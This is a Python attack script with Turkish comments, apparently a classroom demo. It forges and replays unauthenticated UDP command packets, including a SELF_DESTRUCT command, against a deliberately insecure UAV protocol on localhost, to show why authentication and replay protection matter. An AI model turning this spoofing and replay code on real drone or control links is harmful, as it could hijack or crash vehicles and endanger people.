# attacker.py  —  Saldırgan (v1 güvensiz sisteme karşı)
# ======================================================================
# Bu betik, güvensiz v1 protokolünün zafiyetlerini SÖMÜREN saldırgandır.
# Hiçbir özel yetki/araç gerektirmez: sadece UDP soketi. Çünkü v1'de
# kimlik doğrulama ve tekrar koruması YOK — saldırgan bundan faydalanır.
#
# İki saldırı içerir:
#   1) INJECTION (Enjeksiyon / Spoofing): Saldırgan, UAV'ın komut portuna
#      (9999) kendi uydurduğu bir komut paketi yollar. UAV "bu kimden geldi?"
#      diye sormadığı için sahte komutu uygular. -> Kimlik doğrulama açığı.
#   2) REPLAY (Tekrar): Daha önce gönderilmiş geçerli bir komut paketi
#      aynen tekrar gönderilir. UAV sıra no / zaman kontrolü yapmadığı için
#      her seferinde yeniden uygular. -> Tekrar koruması açığı.
#
# NOT: Gerçek dünyada saldırgan bu paketleri telsiz sinyalini dinleyerek
# yakalardı (Wireshark bölümünde paketlerin şifresiz = okunabilir olduğunu
# göstereceğiz). Burada localhost üzerinde aynı etkiyi doğrudan üretiyoruz.
# ======================================================================

import socket
import json
import time
import sys

# UAV'ın komut dinlediği adres. Saldırgan bu adresi bilir (ya da dinleyerek öğrenir).
UAV_ADDRESS = ("127.0.0.1", 9999)

# Saldırganın kendi UDP soketi. Hiçbir kimlik/anahtar yok — herkes soket açabilir.
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)


def inject(command):
    """
    ENJEKSİYON SALDIRISI
    --------------------
    Gerçek yer istasyonuymuş gibi davranıp sahte bir komut paketi üretir
    ve doğrudan UAV'a yollar. v1 paket formatı açık (şifresiz) JSON olduğu
    için saldırgan formatı kolayca taklit edebilir.
    """
    packet = {
        "type": "COMMAND",
        "seq": 9999,                 # rastgele bir sıra no — UAV kontrol etmiyor
        "timestamp": int(time.time()),
        "data": command             # saldırganın seçtiği komut (örn. SELF_DESTRUCT)
    }
    raw = json.dumps(packet).encode("utf-8")
    sock.sendto(raw, UAV_ADDRESS)   # paketi UAV'ın portuna gönder
    print(f"[ATTACKER] Injected forged command: {command}")
    print(f"           Sent bytes: {raw.decode()}")


def replay(captured_packet, times=3, delay=1.0):
    """
    TEKRAR (REPLAY) SALDIRISI
    -------------------------
    Daha önce yakalanmış GEÇERLİ bir komut paketini (ham baytlar) hiç
    değiştirmeden tekrar tekrar gönderir. v1'de sıra no / nonce / zaman
    kontrolü olmadığı için UAV her kopyayı yeni komutmuş gibi uygular.
    """
    print(f"[ATTACKER] Replaying captured packet {times} times...")
    for i in range(times):
        sock.sendto(captured_packet, UAV_ADDRESS)
        print(f"           replay #{i+1}: {captured_packet.decode()}")
        time.sleep(delay)


def menu():
    """Sunumda canlı kullanmak için basit bir menü."""
    print("=" * 55)
    print(" ATTACKER CONSOLE — target UAV 127.0.0.1:9999 (v1)")
    print("=" * 55)
    print(" 1) Inject CLIMB            (sahte 'yüksel' komutu)")
    print(" 2) Inject TURN_LEFT        (sahte 'sola dön' komutu)")
    print(" 3) Inject SELF_DESTRUCT    (kritik: aracı düşür)")
    print(" 4) Inject custom command   (elle komut yaz)")
    print(" 5) Replay attack           (bir komutu 3 kez tekrarla)")
    print(" 0) Exit")
    while True:
        choice = input("\nattacker> ").strip()
        if choice == "1":
            inject("CLIMB")
        elif choice == "2":
            inject("TURN_LEFT")
        elif choice == "3":
            inject("SELF_DESTRUCT")
        elif choice == "4":
            inject(input("command: ").strip().upper())
        elif choice == "5":
            # "Yakalanmış" bir komut paketi: gerçek hayatta telsizden dinlenir.
            captured = json.dumps({
                "type": "COMMAND", "seq": 42,
                "timestamp": int(time.time()), "data": "CLIMB"
            }).encode("utf-8")
            replay(captured, times=3, delay=1.0)
        elif choice == "0":
            print("bye")
            break
        else:
            print("geçersiz seçim")


if __name__ == "__main__":
    menu()